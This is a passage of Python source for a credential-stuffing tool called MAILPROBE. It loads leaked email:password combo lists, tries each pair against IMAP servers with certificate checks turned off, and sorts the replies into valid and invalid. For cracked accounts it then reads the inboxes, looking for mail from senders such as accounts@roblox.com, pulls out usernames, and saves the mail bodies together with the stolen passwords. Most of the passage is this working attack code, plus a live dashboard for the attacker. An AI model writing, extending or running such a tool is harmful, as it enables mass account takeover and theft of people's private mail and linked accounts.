    "email.in": "imap.email.in",
    "email.pk": "imap.email.pk",
    "email.bd": "imap.email.bd",
    "email.lk": "imap.email.lk",
    "email.np": "imap.email.np",
    "email.bt": "imap.email.bt",
    "email.mv": "imap.email.mv",
    "email.af": "imap.email.af",
    # Oceania
    "email.au": "imap.email.au",
    "email.nz": "imap.email.nz",
    "email.fj": "imap.email.fj",
    "email.pg": "imap.email.pg",
    "email.ws": "imap.email.ws",
    "email.to": "imap.email.to",
    # Africa
    "email.za": "imap.email.za",
    "email.ng": "imap.email.ng",
    "email.ke": "imap.email.ke",
    "email.gh": "imap.email.gh",
    "email.eg": "imap.email.eg",
    "email.ma": "imap.email.ma",
    "email.dz": "imap.email.dz",
    "email.tn": "imap.email.tn",
    "email.ly": "imap.email.ly",
    "email.sd": "imap.email.sd",
    "email.et": "imap.email.et",
    "email.tz": "imap.email.tz",
    "email.ug": "imap.email.ug",
    "email.rw": "imap.email.rw",
    "email.sn": "imap.email.sn",
    "email.ci": "imap.email.ci",
    "email.cm": "imap.email.cm",
    "email.zw": "imap.email.zw",
    "email.zm": "imap.email.zm",
    "email.mz": "imap.email.mz",
    "email.ao": "imap.email.ao",
    "email.bw": "imap.email.bw",
    "email.na": "imap.email.na",
    "email.mu": "imap.email.mu",
    "email.mg": "imap.email.mg",
    # LatAm
    "email.br": "imap.email.br",
    "email.ar": "imap.email.ar",
    "email.cl": "imap.email.cl",
    "email.co": "imap.email.co",
    "email.pe": "imap.email.pe",
    "email.ve": "imap.email.ve",
    "email.ec": "imap.email.ec",
    "email.uy": "imap.email.uy",
    "email.py": "imap.email.py",
    "email.bo": "imap.email.bo",
    "email.mx": "imap.email.mx",
    "email.gt": "imap.email.gt",
    "email.hn": "imap.email.hn",
    "email.sv": "imap.email.sv",
    "email.ni": "imap.email.ni",
    "email.cr": "imap.email.cr",
    "email.pa": "imap.email.pa",
    "email.do": "imap.email.do",
    "email.cu": "imap.email.cu",
    "email.ht": "imap.email.ht",
    "email.jm": "imap.email.jm",
    "email.tt": "imap.email.tt",
    "email.bs": "imap.email.bs",
    "email.bb": "imap.email.bb",
    # Middle East generic
    "email.sa": "imap.email.sa",
    "email.ae": "imap.email.ae",
    "email.qa": "imap.email.qa",
    "email.kw": "imap.email.kw",
    "email.bh": "imap.email.bh",
    "email.om": "imap.email.om",
    "email.jo": "imap.email.jo",
    "email.lb": "imap.email.lb",
    "email.sy": "imap.email.sy",
    "email.iq": "imap.email.iq",
    "email.ir": "imap.email.ir",
    "email.il": "imap.email.il",
    "email.ps": "imap.email.ps",
    "email.ye": "imap.email.ye",
}

for _domain, _host in _BULK_MISC.items():
    if _domain not in PROVIDERS:
        PROVIDERS[_domain] = (_host, 993, "ssl")


# ═══════════════════════════════════════════════════════════════
#  PROVIDER RUNTIME
# ═══════════════════════════════════════════════════════════════

def resolve_provider(email: str) -> list[tuple[str, int, str]]:
    """
    Return an ordered candidate list of (host, port, mode) for a given
    email address. First entry is the most likely; the rest are fallbacks
    used when the primary host fails with a network-level error.
    """
    domain = email.rsplit("@", 1)[-1].lower().strip()

    # Exact match in registry.
    if domain in PROVIDERS:
        host, port, mode = PROVIDERS[domain]
        return [(host, port, mode)]

    # Otherwise, try the two conventional hosts.
    return [
        (f"imap.{domain}", 993, "ssl"),
        (f"mail.{domain}", 993, "ssl"),
    ]


def provider_count() -> int:
    return len(PROVIDERS)


def is_known(email: str) -> bool:
    return email.rsplit("@", 1)[-1].lower().strip() in PROVIDERS


# ═══════════════════════════════════════════════════════════════
#  PART 2 ends here. Run `next` for PART 3 — IMAP engine,
#  combo loader, ssl context, error classifier.
# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
#  SSL CONTEXT
# ═══════════════════════════════════════════════════════════════

_SSL_CTX = ssl.create_default_context()
_SSL_CTX.check_hostname = False
_SSL_CTX.verify_mode = ssl.CERT_NONE
try:
    _SSL_CTX.set_ciphers("DEFAULT@SECLEVEL=1")
except ssl.SSLError:
    pass


# ═══════════════════════════════════════════════════════════════
#  ERROR CLASSIFIER
# ═══════════════════════════════════════════════════════════════
#  Buckets every server response into one of:
#    VALID   — login succeeded
#    INVALID — credentials definitively rejected
#    ERROR   — network, TLS, timeout, unknown protocol failure
#    BLOCKED — server refused for policy reasons (rate limit, IP ban)

AUTH_FAIL_RE = (
    "authentication failed",
    "authenticationfailed",
    "invalid credentials",
    "invalid login",
    "invalid password",
    "invalid user",
    "invalid username",
    "login failed",
    "login invalid",
    "bad credentials",
    "username or password",
    "incorrect password",
    "incorrect username",
    "wrong password",
    "wrong user",
    "no such user",
    "user not found",
    "account disabled",
    "account locked",
    "account suspended",
    "account blocked",
    "unauthorized",
    "auth error",
    "auth failure",
    "[auth]",
    "not authorized",
    "authenticationerror",
    "protocolerror",
    "access denied",
    "authorization failed",
)

BLOCK_RE = (
    "too many",
    "rate limit",
    "ratelimit",
    "throttled",
    "try again later",
    "temporarily blocked",
    "ip blacklisted",
    "blocked by",
    "suspicious activity",
    "captcha",
)

NET_FAIL_RE = (
    "timed out",
    "timeout",
    "etimedout",
    "econnrefused",
    "enotfound",
    "ehostunreach",
    "enetunreach",
    "econnreset",
    "econnaborted",
    "socket",
    "network",
    "dns",
    "unreachable",
    "handshake",
    "certificate",
    "ssl",
    "tls",
    "unexpected eof",
    "connection refused",
    "connection reset",
    "connection aborted",
    "name or service not known",
    "no route to host",
    "temporary failure",
    "getaddrinfo",
)


def classify_error(err: Any) -> tuple[str, str]:
    """
    Map an exception or raw response string into (bucket, message).
    Message is trimmed and safe for display.
    """
    if err is None:
        return ("ERROR", "unknown")

    raw = getattr(err, "response", None) or getattr(err, "args", None)
    if isinstance(err, BaseException):
        parts = []
        if getattr(err, "response", None):
            parts.append(str(err.response))
        parts.append(str(err))
        raw = " ".join(p for p in parts if p)

    if isinstance(raw, tuple):
        raw = " ".join(str(x) for x in raw if x)
    elif not isinstance(raw, str):
        raw = str(raw) if raw is not None else "unknown"

    msg = " ".join(raw.replace("\r", " ").replace("\n", " ").split())
    low = msg.lower()

    if any(t in low for t in BLOCK_RE):
        return ("BLOCKED", msg[:120])

    if any(t in low for t in AUTH_FAIL_RE):
        return ("INVALID", msg[:120])

    if any(t in low for t in NET_FAIL_RE):
        return ("ERROR", msg[:120])

    # SSL certificate verify failures surface as ssl.SSLCertVerificationError.
    if isinstance(err, ssl.SSLError):
        return ("ERROR", msg[:120])

    if isinstance(err, (socket.timeout, TimeoutError)):
        return ("ERROR", "timeout")

    if isinstance(err, socket.gaierror):
        return ("ERROR", "dns")

    # Default: server spoke, but the wording isn't one we recognize.
    return ("INVALID", msg[:120] or "unknown")


# ═══════════════════════════════════════════════════════════════
#  SINGLE ATTEMPT
# ═══════════════════════════════════════════════════════════════

def _attempt(
    email: str,
    password: str,
    host: str,
    port: int,
    mode: str,
    timeout: float = TIMEOUT,
) -> dict:
    """
    Attempt a single IMAP login. Returns a result dict.

    mode:
      "ssl"      — implicit TLS, typically port 993
      "starttls" — plaintext connect then STARTTLS, typically port 143
      "plain"    — no TLS (rare, legacy servers)
    """
    started = time.time()
    conn: Optional[imaplib.IMAP4] = None
    try:
        if mode == "ssl":
            conn = imaplib.IMAP4_SSL(host, port, ssl_context=_SSL_CTX, timeout=timeout)
        else:
            conn = imaplib.IMAP4(host, port, timeout=timeout)
            if mode == "starttls":
                conn.starttls(ssl_context=_SSL_CTX)

        try:
            conn.login(email, password)
        except imaplib.IMAP4.error as auth_err:
            bucket, msg = classify_error(auth_err)
            return {
                "email": email,
                "password": password,
                "host": host,
                "port": port,
                "mode": mode,
                "status": bucket,
                "info": msg,
                "elapsed": time.time() - started,
            }

        # Authenticated. Try a graceful logout, then a fast shutdown.
        try:
            conn.logout()
        except Exception:
            try:
                conn.shutdown()
            except Exception:
                pass

        return {
            "email": email,
            "password": password,
            "host": host,
            "port": port,
            "mode": mode,
            "status": "VALID",
            "info": "authenticated",
            "elapsed": time.time() - started,
        }

    except (socket.timeout, TimeoutError):
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": "ERROR", "info": "timeout",
            "elapsed": time.time() - started,
        }
    except socket.gaierror:
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": "ERROR", "info": "dns",
            "elapsed": time.time() - started,
        }
    except ssl.SSLError as e:
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": "ERROR", "info": str(e)[:80],
            "elapsed": time.time() - started,
        }
    except (ConnectionRefusedError, ConnectionResetError, ConnectionAbortedError,
            BrokenPipeError, OSError) as e:
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": "ERROR", "info": str(e)[:80],
            "elapsed": time.time() - started,
        }
    except imaplib.IMAP4.error as e:
        bucket, msg = classify_error(e)
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": bucket, "info": msg,
            "elapsed": time.time() - started,
        }
    except Exception as e:
        bucket, msg = classify_error(e)
        return {
            "email": email, "password": password, "host": host, "port": port,
            "mode": mode, "status": bucket, "info": msg,
            "elapsed": time.time() - started,
        }
    finally:
        if conn is not None:
            try:
                conn.shutdown()
            except Exception:
                pass


# ═══════════════════════════════════════════════════════════════
#  CHECK COMBO (with fallback)
# ═══════════════════════════════════════════════════════════════

def check_combo(email: str, password: str) -> dict:
    """
    Check one credential pair against its provider (with fallback).
    Stops at first non-ERROR result; ERROR keeps trying fallbacks.
    """
    candidates = resolve_provider(email)

    last: Optional[dict] = None
    for idx, (host, port, mode) in enumerate(candidates):
        result = _attempt(email, password, host, port, mode)

        # VALID or INVALID → terminal.
        if result["status"] in ("VALID", "INVALID"):
            return result

        # BLOCKED → terminal, no point retrying.
        if result["status"] == "BLOCKED":
            return result

        last = result

        # If we've burned the fallback budget, bail.
        if idx + 1 >= MAX_FALLBACK:
            break

    return last or {
        "email": email, "password": password, "host": "", "port": 0,
        "mode": "", "status": "ERROR", "info": "no candidate host",
        "elapsed": 0.0,
    }


# ═══════════════════════════════════════════════════════════════
#  COMBO LOADER
# ═══════════════════════════════════════════════════════════════

def _parse_line(line: str) -> Optional[tuple[str, str]]:
    """
    Parse a combo line. Accepts separators ':', '|', ';', ',' or tab.
    Skips blank lines and '#' comments.
    """
    s = line.strip()
    if not s or s.startswith("#"):
        return None

    # Prefer the first separator that appears, so a password may contain others.
    for sep in (":", "|", ";", "\t", ","):
        if sep in s:
            email, _, password = s.partition(sep)
            email = email.strip()
            password = password.strip()
            if email and password and "@" in email:
                return (email, password)
            return None

    return None


def load_combos(path: str | Path) -> list[tuple[str, str]]:
    """
    Load combos from file. De-duplicates case-insensitively on the email
    but keeps the password case-sensitive.
    """
    p = Path(path)
    if not p.exists() or not p.is_file():
        raise FileNotFoundError(f"not a file: {path}")

    seen: set[tuple[str, str]] = set()
    out: list[tuple[str, str]] = []

    with p.open("r", encoding="utf-8", errors="ignore", newline="") as fh:
        for raw in fh:
            parsed = _parse_line(raw)
            if parsed is None:
                continue
            email, password = parsed
            key = (email.lower(), password)
            if key in seen:
                continue
            seen.add(key)
            out.append((email, password))

    return out


def load_stats(combos: list[tuple[str, str]]) -> dict:
    """Return breakdown stats used for the setup panel."""
    total = len(combos)
    known = sum(1 for e, _ in combos if is_known(e))
    unknown = total - known
    domains = {e.rsplit("@", 1)[-1].lower() for e, _ in combos}
    return {
        "total": total,
        "known": known,
        "unknown": unknown,
        "domains": len(domains),
    }


# ═══════════════════════════════════════════════════════════════
#  RESULT STORE
# ═══════════════════════════════════════════════════════════════

class ResultStore:
    """
    Thread-safe accumulator of results plus counters and rate tracking.
    Feeds the live UI without requiring locks around the renderer.
    """

    def __init__(self, total: int) -> None:
        self._lock = threading.Lock()
        self.total = total
        self.done = 0
        self.valid = 0
        self.invalid = 0
        self.error = 0
        self.blocked = 0
        self.results: list[dict] = []
        self.valid_hits: list[dict] = []
        self.recent: deque[dict] = deque(maxlen=RECENT_LOG)
        self.recent_valid: deque[dict] = deque(maxlen=RECENT_VALID)
        self.started_at = time.time()
        self._last_tick = self.started_at
        self._last_done = 0
        self._window: deque[tuple[float, int]] = deque(maxlen=30)

    def add(self, result: dict) -> None:
        with self._lock:
            self.done += 1
            status = result.get("status", "ERROR")
            if status == "VALID":
                self.valid += 1
                self.valid_hits.append(result)
                self.recent_valid.appendleft(result)
            elif status == "INVALID":
                self.invalid += 1
            elif status == "BLOCKED":
                self.blocked += 1
            else:
                self.error += 1

            self.results.append(result)
            self.recent.appendleft(result)

            now = time.time()
            self._window.append((now, self.done))
            if now - self._last_tick >= 0.5:
                self._last_done = self.done
                self._last_tick = now

    def snapshot(self) -> dict:
        with self._lock:
            return {
                "total": self.total,
                "done": self.done,
                "valid": self.valid,
                "invalid": self.invalid,
                "error": self.error,
                "blocked": self.blocked,
                "results": list(self.results),
                "valid_hits": list(self.valid_hits),
                "recent": list(self.recent),
                "recent_valid": list(self.recent_valid),
                "started_at": self.started_at,
            }

    def rate(self) -> float:
        with self._lock:
            if len(self._window) < 2:
                return 0.0
            t0, n0 = self._window[0]
            t1, n1 = self._window[-1]
            if t1 - t0 <= 0:
                return 0.0
            return (n1 - n0) / (t1 - t0)

    def eta_seconds(self) -> Optional[float]:
        rate = self.rate()
        if rate <= 0:
            return None
        with self._lock:
            remaining = self.total - self.done
        return remaining / rate

    def elapsed(self) -> float:
        return time.time() - self.started_at


# ═══════════════════════════════════════════════════════════════
#  EXPORT HELPERS
# ═══════════════════════════════════════════════════════════════

def _stamp() -> str:
    return datetime.now().strftime("%Y%m%d_%H%M%S")


def _ensure_outdir() -> Path:
    d = Path(OUTPUT_DIR)
    d.mkdir(parents=True, exist_ok=True)
    return d


def _live_append(filename: str, line: str) -> None:
    """Append one result line live as it comes in."""
    d = _ensure_outdir()
    with (d / filename).open("a", encoding="utf-8") as fh:
        fh.write(line + "\n")


def save_valid_hits(results: list[dict], prefix: str = "valid") -> Optional[Path]:
    if not results:
        return None
    d = _ensure_outdir()
    path = d / f"{prefix}_{_stamp()}.txt"
    with path.open("w", encoding="utf-8") as fh:
        for r in results:
            fh.write(f"{r['email']}:{r['password']}\n")
    return path


def save_csv(results: list[dict], prefix: str = "results") -> Optional[Path]:
    if not results:
        return None
    d = _ensure_outdir()
    path = d / f"{prefix}_{_stamp()}.csv"
    fields = ["email", "password", "status", "host", "port", "mode", "elapsed", "info"]
    with path.open("w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=fields, extrasaction="ignore")
        w.writeheader()
        for r in results:
            w.writerow(r)
    return path


def save_json(results: list[dict], prefix: str = "results") -> Optional[Path]:
    if not results:
        return None
    import json
    d = _ensure_outdir()
    path = d / f"{prefix}_{_stamp()}.json"
    with path.open("w", encoding="utf-8") as fh:
        json.dump(results, fh, indent=2, default=str)
    return path


# ════════════════════════════════════════════════════════════════
#  INBOX READER
# ════════════════════════════════════════════════════════════════


def load_inbox_senders(path: Path = INBOX_SENDERS_FILE) -> list[str]:
    """Return sender addresses to match in inboxes (default accounts@roblox.com)."""
    senders: list[str] = list(INBOX_DEFAULT_SENDERS)
    p = Path(path)
    if p.exists() and p.is_file():
        with p.open("r", encoding="utf-8", errors="ignore") as fh:
            for raw in fh:
                s = raw.strip().lower()
                if not s or s.startswith("#"):
                    continue
                if "@" in s:
                    senders.append(s)
    seen: set[str] = set()
    uniq: list[str] = []
    for s in senders:
        if s not in seen:
            seen.add(s)
            uniq.append(s)
    return uniq


def _decode_mime_header(value: Optional[str]) -> str:
    if not value:
        return ""
    parts = decode_header(value)
    out: list[str] = []
    for part, charset in parts:
        if isinstance(part, bytes):
            out.append(part.decode(charset or "utf-8", errors="replace"))
        else:
            out.append(str(part))
    return " ".join(out).strip()


def _get_text_body(msg) -> str:
    text = ""
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ctype = part.get_content_type()
                disp = str(part.get("Content-Disposition", ""))
                if "attachment" in disp:
                    continue
                payload = part.get_payload(decode=True)
                charset = part.get_content_charset() or "utf-8"
                if ctype == "text/plain":
                    chunk = payload.decode(charset, errors="replace") if isinstance(payload, bytes) else str(payload)
                    text += chunk
                elif ctype == "text/html" and not text:
                    html = payload.decode(charset, errors="replace") if isinstance(payload, bytes) else str(payload)
                    text += re.sub(r"<[^>]+>", " ", html)
        else:
            payload = msg.get_payload(decode=True)
            charset = msg.get_content_charset() or "utf-8"
            text = payload.decode(charset, errors="replace") if isinstance(payload, bytes) else str(payload)
    except Exception:
        pass
    return re.sub(r"\s+", " ", text).strip()


def read_inbox(
    email: str,
    password: str,
    host: str,
    port: int,
    mode: str,
    senders: list[str],
    limit: int = INBOX_MAX_PER_ACCOUNT,
    timeout: float = TIMEOUT,
) -> list[dict]:
    """
    Log into one IMAP account, select INBOX, search for mails from `senders`,
    and return up to `limit` parsed messages with body text extracted.
    """
    mails: list[dict] = []
    conn: Optional[imaplib.IMAP4] = None
    try:
        if mode == "ssl":
            conn = imaplib.IMAP4_SSL(host, port, ssl_context=_SSL_CTX, timeout=timeout)
        else:
            conn = imaplib.IMAP4(host, port, timeout=timeout)
            if mode == "starttls":
                conn.starttls(ssl_context=_SSL_CTX)

        typ, _ = conn.login(email, password)
        if typ != "OK":
            return mails

        try:
            conn.select("INBOX", readonly=True)
        except Exception:
            return mails

        for sender in senders:
            typ, data = conn.search(None, f'(FROM "{sender}")')
            if typ != "OK":
                continue
            ids = data[0].split() if data and data[0] else []
            for mid in ids[-limit:]:
                typ, msg_data = conn.fetch(mid, "(RFC822)")
                if typ != "OK" or not msg_data:
                    continue
                raw = msg_data[0][1] if isinstance(msg_data[0], tuple) else msg_data[0]
                try:
                    msg = email.message_from_bytes(raw)
                except Exception:
                    continue
                body = _get_text_body(msg)
                uname = ""
                m = _USERNAME_RE.search(body)
                if m:
                    uname = m.group(1)
                mails.append({
                    "email": email,
                    "password": password,
                    "from": _decode_mime_header(msg.get("From")),
                    "subject": _decode_mime_header(msg.get("Subject")),
                    "date": msg.get("Date"),
                    "sender_matched": sender,
                    "body": body[:2000],
                    "username": uname,
                    "host": host,
                    "port": port,
                    "mode": mode,
                })
                if len(mails) >= limit:
                    break
            if len(mails) >= limit:
                break

        try:
            conn.close()
        except Exception:
            pass
        try:
            conn.logout()
        except Exception:
            pass
    except Exception:
        pass
    finally:
        if conn is not None:
            try:
                conn.shutdown()
            except Exception:
                pass
    return mails


def sweep_inboxes(valid_hits: list[dict], senders: list[str],
                  limit: int = INBOX_MAX_PER_ACCOUNT) -> list[dict]:
    """Read inboxes for every valid hit and return enriched records."""
    out: list[dict] = []
    for hit in valid_hits:
        mails = read_inbox(
            hit.get("email", ""),
            hit.get("password", ""),
            hit.get("host", ""),
            int(hit.get("port", 993) or 993),
            hit.get("mode", "ssl"),
            senders,
            limit=limit,
        )
        out.extend(mails)
    return out


def save_inbox_hits(records: list[dict], prefix: str = "inbox") -> Optional[Path]:
    if not records:
        return None
    d = _ensure_outdir()
    path = d / f"{prefix}_{_stamp()}.txt"
    with path.open("w", encoding="utf-8") as fh:
        for r in records:
            fh.write("=" * 60 + "\n")
            fh.write(f"ACC : {r.get('email','')}:{r.get('password','')}\n")
            fh.write(f"FROM: {r.get('from','')}\n")
            fh.write(f"SBJ : {r.get('subject','')}\n")
            fh.write(f"DATE: {r.get('date','')}\n")
            fh.write(f"MATCH: {r.get('sender_matched','')}\n")
            uname = r.get("username") or ""
            fh.write(f"USER: {uname}\n")
            fh.write("- body -\n")
            fh.write((r.get("body") or "") + "\n\n")
    return path


def _sanitize_email_filename(email: str) -> str:
    safe = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in email)
    return safe or "unknown"


def save_inbox_per_email(records: list[dict]) -> list[Path]:
    """Write one inbox_<email> file per account."""
    if not records:
        return []
    d = _ensure_outdir()
    grouped: dict[str, list[dict]] = {}
    for r in records:
        grouped.setdefault(r.get("email", ""), []).append(r)
    paths: list[Path] = []
    for email, recs in grouped.items():
        path = d / f"inbox_{_sanitize_email_filename(email)}.txt"
        with path.open("w", encoding="utf-8") as fh:
            for r in recs:
                fh.write("=" * 60 + "\n")
                fh.write(f"ACC : {r.get('email','')}:{r.get('password','')}\n")
                fh.write(f"FROM: {r.get('from','')}\n")
                fh.write(f"SBJ : {r.get('subject','')}\n")
                fh.write(f"DATE: {r.get('date','')}\n")
                fh.write(f"MATCH: {r.get('sender_matched','')}\n")
                uname = r.get("username") or ""
                fh.write(f"USER: {uname}\n")
                fh.write("- body -\n")
                fh.write((r.get("body") or "") + "\n\n")
        paths.append(path)
    return paths



# ═══════════════════════════════════════════════════════════════
#  PART 3 ends here. Run `next` for PART 4 — UI widgets:
#  banner, setup panel, live dashboard, stats, log table,
#  progress bar, valid panel, help footer.
# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
#  UI HELPERS
# ═══════════════════════════════════════════════════════════════

_SPINNER_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
_SPIN_IDX = 0


def _spin() -> str:
    global _SPIN_IDX
    _SPIN_IDX = (_SPIN_IDX + 1) % len(_SPINNER_FRAMES)
    return _SPINNER_FRAMES[_SPIN_IDX]


def _fmt_num(n: float) -> str:
    if n >= 1_000_000:
        return f"{n/1_000_000:.1f}M"
    if n >= 1_000:
        return f"{n/1_000:.1f}K"
    return str(int(n))


def _fmt_time(sec: float) -> str:
    if sec < 0 or sec != sec:
        return "--:--"
    sec = int(sec)
    m, s = divmod(sec, 60)
    h, m = divmod(m, 60)
    if h:
        return f"{h:02d}:{m:02d}:{s:02d}"
    return f"{m:02d}:{s:02d}"


def _short(s: str, n: int) -> str:
    s = "" if s is None else str(s)
    return s if len(s) <= n else s[: n - 1] + "…"


def _status_style(status: str) -> tuple[str, str]:
    """Return (icon, rich style) for a status bucket."""
    return {
        "VALID":   ("✔", "success"),
        "INVALID": ("✘", "danger"),
        "ERROR":   ("⚠", "warning"),
        "BLOCKED": ("⛔", "accent"),
    }.get(status, ("·", "dim"))


# ═══════════════════════════════════════════════════════════════
#  BANNER
# ═══════════════════════════════════════════════════════════════

def banner_render() -> RenderableType:
    art = Text(BANNER, style="banner")
    meta = Text.assemble(
        ("IMAP CREDENTIAL VERIFIER", "title"),
        ("   ·   ", "muted"),
        (f"v{VERSION}", "primary"),
        ("   ·   ", "muted"),
        ("Credits ", "dim"),
        ("@r3", "credit"),
    )
    sub = Text.assemble(
        (f"{provider_count():,}", "primary"),
        (" providers mapped", "dim"),
        ("   ·   ", "muted"),
        (f"{WORKERS}", "primary"),
        (" workers", "dim"),
        ("   ·   ", "muted"),
        (f"{TIMEOUT}s", "primary"),
        (" timeout", "dim"),
    )
    return Panel(
        Group(Align.center(art), Align.center(meta), Align.center(sub)),
        box=DOUBLE, border_style="border", padding=(1, 2),
    )


# ═══════════════════════════════════════════════════════════════
#  SETUP PANEL
# ═══════════════════════════════════════════════════════════════

def setup_render(stats: dict, source: str) -> RenderableType:
    grid = Table.grid(padding=(0, 2), expand=True)
    grid.add_column(justify="left", ratio=1, no_wrap=True)
    grid.add_column(justify="right", ratio=1, no_wrap=True)

    grid.add_row(
        Text.assemble(("SOURCE  ", "dim"), (escape(source), "info")),
        Text.assemble((f"{stats['total']:,}", "primary"), (" combos", "dim")),
    )
    grid.add_row(
        Text.assemble(("KNOWN   ", "dim"),
                      (f"{stats['known']:,}", "success"),
                      (" on registry", "dim")),
        Text.assemble((f"{stats['unknown']:,}", "warning"),
                      (" fallback", "dim")),
    )
    grid.add_row(
        Text.assemble(("DOMAINS ", "dim"),
                      (f"{stats['domains']:,}", "primary"),
                      (" unique", "dim")),
        Text.assemble((f"{provider_count():,}", "accent"),
                      (" providers in registry", "dim")),
    )

    return Panel(
        grid,
        title="[title]⌁ LOADED[/]",
        subtitle="[dim]run with ENTER[/]",
        border_style="border",
        box=ROUNDED,
        padding=(0, 2),
    )


# ═══════════════════════════════════════════════════════════════
#  STATS BAR
# ═══════════════════════════════════════════════════════════════

def stats_render(snap: dict, rate: float, elapsed: float,
                 eta: Optional[float]) -> RenderableType:
    done = snap["done"]
    total = snap["total"]

    cells = [
        ("TOTAL",   f"{_fmt_num(total)}",                  "primary"),
        ("CHECKED", f"{_fmt_num(done)}",                   "info"),
        ("VALID",   f"{snap['valid']:,}",                  "success"),
        ("INVALID", f"{snap['invalid']:,}",                "danger"),
        ("ERROR",   f"{snap['error']:,}",                  "warning"),
        ("BLOCKED", f"{snap['blocked']:,}",                "accent"),
        ("RATE",    f"{rate:5.1f}/s",                      "primary"),
        ("ELAPSED", _fmt_time(elapsed),                    "info"),
        ("ETA",     _fmt_time(eta) if eta else "--:--",    "dim"),
    ]

    grid = Table.grid(expand=True)
    for _ in cells:
        grid.add_column(justify="center", ratio=1)

    head = []
    vals = []
    for label, value, style in cells:
        head.append(Text(label, style="dim"))
        vals.append(Text(value, style=style))

    grid.add_row(*head)
    grid.add_row(*vals)

    return Panel(
        grid,
        box=SIMPLE_HEAD,
        border_style="border",
        padding=(0, 1),
    )


# ═══════════════════════════════════════════════════════════════
#  PROGRESS BAR
# ═══════════════════════════════════════════════════════════════

def progress_render(snap: dict, rate: float) -> RenderableType:
    done, total = snap["done"], max(1, snap["total"])
    pct = done / total
    width = 44
    filled = int(round(width * pct))
    filled = max(0, min(width, filled))

    bar = Text()
    bar.append("▰" * filled, style="primary")
    bar.append("▱" * (width - filled), style="muted")
    bar.append(f"  {pct*100:6.2f}%", style="title")
    bar.append("   ", style="dim")
    bar.append(f"{_fmt_num(done)}/{_fmt_num(snap['total'])}", style="info")

    if rate > 0:
        bar.append("   ·   ", style="muted")
        bar.append(f"{rate:5.1f}/s", style="primary")

    spin = _spin()
    bar.append(f"   {spin}", style="accent")

    return Panel(bar, box=MINIMAL, border_style="border", padding=(0, 1))


# ═══════════════════════════════════════════════════════════════
#  LIVE LOG
# ═══════════════════════════════════════════════════════════════

def log_render(recent: list[dict]) -> RenderableType:
    t = Table(
        box=SIMPLE_HEAD, expand=True, show_header=True,
        header_style="title", padding=(0, 1), show_edge=False,
    )
    t.add_column("·",     width=2,  justify="center", no_wrap=True)
    t.add_column("TIME",  width=8,  justify="right",  style="dim", no_wrap=True)
    t.add_column("EMAIL", ratio=3,  overflow="ellipsis", no_wrap=True)
    t.add_column("PW",    ratio=2,  overflow="ellipsis", no_wrap=True, style="dim")
    t.add_column("STAT",  width=9,  justify="center", no_wrap=True)
    t.add_column("ms",    width=6,  justify="right",  style="dim", no_wrap=True)
    t.add_column("HOST",  ratio=2,  overflow="ellipsis", no_wrap=True, style="muted")
    t.add_column("INFO",  ratio=3,  overflow="ellipsis", no_wrap=True, style="dim")

    if not recent:
        t.add_row("", "", "[dim]awaiting first result…[/]", "", "", "", "", "")
    else:
        now = time.time()
        for r in recent:
            icon, style = _status_style(r.get("status", "ERROR"))
            age = now - (now - r.get("elapsed", 0))
            stamp = datetime.now().strftime("%H:%M:%S")
            t.add_row(
                Text(icon, style=style),
                stamp,
                Text(r.get("email", ""), style="info"),
                _short(r.get("password", ""), 24),
                Text(r.get("status", ""), style=style),
                f"{r.get('elapsed', 0.0)*1000:.0f}",
                _short(r.get("host", ""), 32),
                _short(r.get("info", ""), 36),
            )

    return Panel(
        t,
        title="[title]⟡ LIVE LOG[/]",
        border_style="border",
        box=ROUNDED,
        padding=(0, 1),
    )


# ═══════════════════════════════════════════════════════════════
#  VALID HITS
# ═══════════════════════════════════════════════════════════════

def valid_render(recent_valid: list[dict], count: int) -> RenderableType:
    t = Table(
        box=SIMPLE, expand=True, show_header=True,
        header_style="title", padding=(0, 1), show_edge=False,
    )
    t.add_column("EMAIL",   ratio=3, overflow="ellipsis", no_wrap=True, style="success")
    t.add_column("PW",      ratio=2, overflow="ellipsis", no_wrap=True, style="info")
    t.add_column("HOST",    ratio=2, overflow="ellipsis", no_wrap=True, style="muted")
    t.add_column("ms",      width=6, justify="right", style="dim")

    if not recent_valid:
        t.add_row("[dim]—[/]", "[dim]no hits yet[/]", "", "")
    else:
        for r in recent_valid[:12]:
            t.add_row(
                r.get("email", ""),
                _short(r.get("password", ""), 26),
                _short(r.get("host", ""), 28),
                f"{r.get('elapsed', 0.0)*1000:.0f}",
            )

    return Panel(
        t,
        title=f"[success]✦ VALID HITS  [dim]({count:,})[/]",
        border_style="success",
        box=ROUNDED,
        padding=(0, 1),
    )


# ═══════════════════════════════════════════════════════════════
#  FOOTER
# ═══════════════════════════════════════════════════════════════

def footer_render(running: bool, output_hint: str = "") -> RenderableType:
    left = Text.assemble(
        ("CTRL+C ", "primary"), ("stop", "dim"),
        ("   ·   ", "muted"),
        ("CTRL+Q ", "primary"), ("quit", "dim"),
        ("   ·   ", "muted"),
        ("CTRL+L ", "primary"), ("clear", "dim"),
    )
    mid = Text.assemble(
        ("STATE ", "dim"),
        (("RUNNING" if running else "IDLE"), "primary" if running else "dim"),
    )
    right = Text.assemble(
        (output_hint, "dim") if output_hint else ("", ""),
        ("   ·   ", "muted"),
        ("@r3", "credit"),
    )
    grid = Table.grid(expand=True)
    grid.add_column(justify="left", ratio=1)
    grid.add_column(justify="center", ratio=1)
    grid.add_column(justify="right", ratio=1)
    grid.add_row(left, mid, right)
    return grid


# ═══════════════════════════════════════════════════════════════
#  DASHBOARD COMPOSER
# ═══════════════════════════════════════════════════════════════

def dashboard_render(
    snap: dict,
    rate: float,
    eta: Optional[float],
    running: bool,
    output_hint: str = "",
) -> RenderableType:
    """Compose the entire live dashboard into one renderable."""
    elapsed = snap.get("elapsed", time.time() - snap["started_at"])

    top = Panel(
        Group(
            Align.center(Text(BANNER, style="banner")),
            Align.center(Text.assemble(
                ("MAILPROBE ", "title"),
                (f"v{VERSION}", "primary"),
                ("   ·   ", "muted"),
